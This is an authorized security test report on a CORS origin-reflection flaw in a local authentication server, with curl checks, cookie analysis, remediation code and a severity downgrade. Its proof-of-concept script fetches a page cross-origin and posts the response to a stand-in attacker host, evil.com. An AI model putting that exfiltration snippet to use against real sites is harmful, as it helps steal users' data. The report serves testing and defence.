# CORS and Cookie Credential Analysis
**Date:** 2026-01-06  
**Target:** http://localhost:5100 (Qardia Auth Server)  
**Authorization:** AUTHORIZED per campaign.json  
**Tester:** Security Team

---

## Executive Summary

**FINDING: HIGH SEVERITY (NOT CRITICAL)**

The CORS misconfiguration reflects arbitrary origins BUT **does NOT allow credentials**. This significantly limits the attack surface.

---

## Test Results

### Test 1: Access-Control-Allow-Credentials
```bash
curl -v -H "Origin: http://attacker.localhost" http://localhost:5100/ 2>&1 | grep -i "access-control-allow-credentials"
```

**Result:** `Access-Control-Allow-Credentials` header **NOT PRESENT**

**Answer: NO** ❌

---

### Test 2: Full CORS Headers
```bash
curl -v -H "Origin: http://attacker.localhost" http://localhost:5100/ 2>&1 | grep -i "access-control"
```

**Result:**
```
Access-Control-Allow-Origin: http://attacker.localhost
```

**ONLY ONE CORS HEADER PRESENT:**
- `Access-Control-Allow-Origin: http://attacker.localhost` (reflects origin)
- `Access-Control-Allow-Credentials` → **ABSENT**
- `Access-Control-Allow-Headers` → **ABSENT**
- `Access-Control-Allow-Methods` → **ABSENT**

---

### Test 3: Cookie Attributes
```bash
curl -v http://localhost:5100/ 2>&1 | grep -i "set-cookie"
```

**Result:**
```
Set-Cookie: X_CSRF-TOKEN-Qardia.Authentication=CfDJ8...
  path=/; 
  samesite=strict; 
  httponly
```

**Cookie Security Attributes:**
- ✅ `HttpOnly` → JavaScript cannot read
- ✅ `SameSite=Strict` → Browser blocks cross-origin sending
- ❌ `Secure` flag **MISSING** (would prevent HTTP transmission)

---

## Attack Impact Analysis

### What the Browser Does

**Scenario:** Attacker hosts malicious page at `http://evil.com` with:
```javascript
fetch('http://localhost:5100/api/sensitive', {
  credentials: 'include'  // Try to send cookies
})
```

**Browser Behavior:**

1. **Preflight Check:**
   - Browser sees `Access-Control-Allow-Origin: http://evil.com` → Origin allowed ✓
   - Browser looks for `Access-Control-Allow-Credentials: true` → **NOT FOUND** ✗

2. **Decision:**
   - **Browser BLOCKS sending cookies** with the request
   - Browser only sends cookies if BOTH conditions met:
     - `Access-Control-Allow-Origin` matches (✓ yes, wildcard reflection)
     - `Access-Control-Allow-Credentials: true` (✗ NO)

3. **Result:**
   - Attacker can fetch **unauthenticated** endpoints only
   - No session hijacking possible
   - No authenticated data exfiltration

### Defense-in-Depth: SameSite=Strict

Even if `Access-Control-Allow-Credentials: true` was present, the `SameSite=Strict` cookie attribute provides a **second layer of defense**:

- Modern browsers (Chrome 80+, Firefox 69+) would **still block** cookie transmission
- Cookies only sent in **same-site contexts**
- Cross-origin requests (even with CORS) are **cross-site** → blocked

**BUT:** This is not reliable defense because:
- Older browsers ignore `SameSite`
- Misconfiguration can change this flag
- Defense-in-depth should not rely on one control

---

## Severity Assessment

### Original Assessment: CRITICAL
**If** `Access-Control-Allow-Credentials: true` was present:
- ✅ Attacker can exfiltrate authenticated data
- ✅ Full session hijacking
- ✅ CSRF protection bypass
- ✅ Critical PHI breach in healthcare context

### Actual Finding: HIGH
**Because** credentials are NOT allowed:
- ❌ No cookie transmission to attacker
- ✅ Can only access public/unauthenticated endpoints
- ✅ Information disclosure limited to public data
- ⚠️ Still violates CORS security policy
- ⚠️ Exposes API structure to reconnaissance

**SEVERITY: HIGH** (downgraded from CRITICAL)

---

## Exploitation Limitations

### What Attacker CAN Do:
1. **Reconnaissance:** Discover public API endpoints
2. **Information Disclosure:** Exfiltrate unauthenticated data
3. **Fingerprinting:** Map application structure
4. **Bypass CORS for public resources**

### What Attacker CANNOT Do:
1. ❌ Steal session cookies
2. ❌ Exfiltrate authenticated user data
3. ❌ Perform actions on behalf of logged-in users
4. ❌ Access PHI or sensitive medical records

---

## Proof of Concept

### Malicious HTML (Limited Impact)
```html
<!-- Hosted on http://evil.com/steal.html -->
<script>
fetch('http://localhost:5100/', {
  credentials: 'include'  // This will NOT send cookies
})
.then(r => r.text())
.then(data => {
  // This will succeed, but only gets unauthenticated response
  fetch('http://evil.com/log', {
    method: 'POST',
    body: data  // Public login page HTML, no PHI
  });
});
</script>
```

**Result:** Attacker gets public login page, **NOT** authenticated session data.

---

## Recommendations

### Priority 1: Fix CORS Origin Reflection (HIGH)
**Current Code (Vulnerable):**
```csharp
// Reflects any origin
app.UseCors(policy => policy
    .SetIsOriginAllowed(origin => true)  // VULNERABLE
    .AllowAnyHeader()
    .AllowAnyMethod());
```

**Secure Code:**
```csharp
app.UseCors(policy => policy
    .WithOrigins(
        "http://localhost:5200",
        "https://qardia.production.com"
    )
    .AllowAnyHeader()
    .AllowAnyMethod()
    // Do NOT add .AllowCredentials() unless absolutely necessary
);
```

### Priority 2: Add Secure Flag to Cookies (MEDIUM)
**Current:** `SameSite=Strict; HttpOnly`  
**Recommended:** `SameSite=Strict; HttpOnly; Secure`

**Implementation:**
```csharp
services.AddAntiforgery(options =>
{
    options.Cookie.SecurePolicy = CookieSecurePolicy.Always;
    options.Cookie.SameSite = SameSiteMode.Strict;
    options.Cookie.HttpOnly = true;
});
```

### Priority 3: NEVER Add AllowCredentials (CRITICAL)
**DO NOT:**
```csharp
// This would escalate to CRITICAL severity
.AllowCredentials()  // NEVER ADD THIS
```

---

## Testing Commands for Validation

### After Remediation, Verify:
```bash
# Should return 403 or no ACAO header
curl -H "Origin: http://attacker.localhost" -I http://localhost:5100/

# Should only allow whitelisted origins
curl -H "Origin: http://localhost:5200" -I http://localhost:5100/ | grep "Access-Control-Allow-Origin"

# Should NEVER see this header
curl -H "Origin: http://attacker.localhost" -I http://localhost:5100/ | grep "Access-Control-Allow-Credentials"
```

---

## OWASP/CWE Mappings

- **CWE-942:** Overly Permissive Cross-domain Whitelist
- **OWASP Top 10 2021:** A05:2021 – Security Misconfiguration
- **ASVS v4.0:** 14.5.3 (Level 2) - Verify CORS Access-Control-Allow-Origin header uses strict whitelist

---

## Conclusion

**CRITICAL QUESTION ANSWER:**

> When a malicious page makes a cross-origin fetch to localhost:5100, does the browser send the victim's session cookies?

**NO.** The browser does NOT send session cookies because:
1. `Access-Control-Allow-Credentials: true` is **ABSENT**
2. `SameSite=Strict` cookie attribute blocks cross-site transmission
3. Browser enforces CORS credential policy

**Impact:** This reduces the severity from **CRITICAL** to **HIGH**. The CORS misconfiguration is still a significant vulnerability but does not enable full session hijacking or PHI exfiltration.

**Action Required:** Fix CORS origin reflection to whitelist-only approach immediately.
